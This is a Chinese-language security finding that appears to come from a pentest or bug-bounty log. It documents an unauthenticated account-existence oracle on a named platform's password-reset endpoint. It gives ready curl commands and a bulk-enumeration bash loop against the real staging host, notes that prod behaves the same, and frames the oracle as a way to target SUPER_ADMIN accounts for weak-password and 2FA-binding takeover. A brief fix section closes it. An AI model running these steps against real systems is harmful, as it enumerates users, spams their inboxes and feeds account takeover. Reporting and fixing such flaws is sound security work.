# eXlr8 平台 /v1/users/b2b/request-password-reset：零凭据账号存在性 oracle（70B vs 96B 文案二分）

## 结论

`POST /v1/users/b2b/request-password-reset` **不需要任何认证**即可调用，且两条分支返回不同文案与不同字节数：

| 输入 | 响应 | 判定 |
|---|---|---|
| 已注册账号 | `HTTP 200` / **70B** / `{"message":"Password reset OTP has been sent to your email address."}` | 账号存在 |
| 不存在账号 | `HTTP 200` / **96B** / `{"message":"If the email exists in our system, you will receive a password reset OTP shortly."}` | 账号不存在 |

防枚举的"通用文案"只写在了不存在的那一支上；存在的那一支直接回了专属文案（且长度差 26 字节）。
⇒ 零凭据、逐邮箱、稳定可判，构成账号存在性 oracle。可把弱口令验证/2FA 绑定链精确瞄准真实账号
（本平台上见过 `SUPER_ADMIN` 角色的账号），也可用于 account-takeover 前置的邮箱抢占判定。

## 前置条件

- 目标可达（Cloudflare 前置不必绕，直接打域名即可）。
- 零凭据：无 `Authorization`、无 Cookie、无 `storeId` 头。
- **必须直连**：`curl --noproxy '*'` 或 python `http.client` / `requests(trust_env=False)`；
  本机 mitmproxy 会改写响应体，是最常见的假阴性来源。

## 复现步骤

```bash
H=https://stage-platform-exlr8.exlr8now.com      # prod 同构：prod-platform-exlr8.exlr8now.com
J='Content-Type: application/json'
```

### 0) 契约对照（必做：先证明端点真的在业务层执行）

```bash
curl -sk --noproxy '*' -X POST "$H/v1/users/b2b/request-password-reset" \
  -H "$J" --data '{}' -w '\n[%{http_code} %{size_download}]\n'
```

期望：`400` / `102B` / `{"error":"Invalid request","errCode":"BAD_REQUEST"}`

说明：DTO 解码发生在一切校验之前，端点没有被全局鉴权中间件拦成 `401 UNAUTHORIZED`
（对照同主机其他路径，基线是 `401` / `103B` / `{"error":"unauthenticated","errCode":"UNAUTHORIZED"}`）。

### 1) 阳性：已知存在的账号

```bash
curl -sk --noproxy '*' -X POST "$H/v1/users/b2b/request-password-reset" \
  -H "$J" --data '{"email":"<已知已注册邮箱>"}' \
  -w '\n[%{http_code} %{size_download}]\n'
```

期望：`200` / `70B`

```json
{"message":"Password reset OTP has been sent to your email address."}
```

### 2) 阴性：随机不存在的邮箱

```bash
curl -sk --noproxy '*' -X POST "$H/v1/users/b2b/request-password-reset" \
  -H "$J" --data "{\"email\":\"zz-nosuch-$RANDOM@example.com\"}" \
  -w '\n[%{http_code} %{size_download}]\n'
```

期望：`200` / `96B`

```json
{"message":"If the email exists in our system, you will receive a password reset OTP shortly."}
```

### 3) 稳定性要求（决定能不能下结论）

- 阳性 ≥2 个不同账号各打 1–3 次，全为 70B 才算成立
  （本实例实测 3/3）。
- 阴性 ≥2 个随机邮箱（含站外域名）全为 96B（本实例 3/3）。
- 只打 1 个邮箱就下结论 = 不可信，单账号可能是文案分支的偶然。

### 4) 批量判定（控制节奏）

```bash
while read -r EM; do
  R=$(curl -sk --noproxy '*' -X POST "$H/v1/users/b2b/request-password-reset" \
        -H "$J" --data "{\"email\":\"$EM\"}" -w '|%{http_code}|%{size_download}')
  echo "$R  $EM"
  sleep 2
done < emails.txt
```

判读：

| 观察 | 结论 |
|---|---|
| `200 \| 70B` + `Password reset OTP has been sent to your email address.` | 已注册 |
| `200 \| 96B` + `If the email exists in our system…` | 不存在 |
| `400 \| 102B` + `BAD_REQUEST` | 请求体缺 `email` 或不是合法 JSON |
| `401 \| 103B` + `UNAUTHORIZED` | 该挂载点已补守卫，本 oracle 失效 |
| `429` | 触发发信限流，退避后重试 |

## 影响与定界

- 已证实：零凭据判定任意邮箱是否为平台账号（可精确瞄准 `SUPER_ADMIN` 账号，服务于弱凭据验证面与
  2FA 绑定链，而不是盲打账号池）。
- **未证实**：未取得任何会话或凭据；不会因此拿到重置 OTP（信投递到目标邮箱）。
- 该端点**会真实发信**：批量枚举会骚扰账号并触发风控/发信配额，本实例只打了 6 个输入。
- 与同主机其他枚举面互相独立（例：`/v1/users/b2b/2fa/setup` 的 `404 RECORD_NOT_FOUND` vs
  `401 UNAUTHORIZED` 二分），端点/判据/语义都不同，不要混写成同一条。

## 失败时的常见原因

1. **两端文案相同、字节相同**：站点已统一文案（oracle 不成立），换端点或换判据。
2. **两端都 400**：`email` 字段名不对（本族是 `email`，不是 `username` / `mail`）。
3. **401 UNAUTHORIZED**：该挂载点补了鉴权守卫；此时本条前提推翻（实测零凭据 200）。
4. **走代理**：本机 mitmproxy 会改响应体，导致 70B/96B 判据被污染 → 必须 `--noproxy '*'`。
5. **429 / 5xx**：发信子系统限流或抖动，隔窗口重试；若长期 5xx 则差分可能反转成"存在=500"形态
   （参见 better-auth 系同类现象，判据要以正负对照实测为准，不要照抄字节数）。

## 修复口径

- 统一两条分支的文案与状态码（存在与不存在都回同一句、同一字节数）。
- 服务端异步发信，别让发信结果影响 HTTP 响应形态。
- 对发信类端点按邮箱 + IP 双维度限流，并加人机校验。

## 同族/关联条目

- `exlr8-stage-users-b2b-dpadmin-cross-tenant-user-directory`：同主机 `/v1/users/b2b` 授权缺失（需 token），
  与本条（零凭据）互补。
- `exlr8-上游-b2b-登录弱口令-test-123-…`：拿到真实账号后用它做弱凭据验证，本 oracle 就是它的瞄准镜。
- `kstore-crm-stage-b2b-login-missing-auth-guard`：同族 CRM 主机 `/v1/users/b2b/*` 子树漏挂守卫。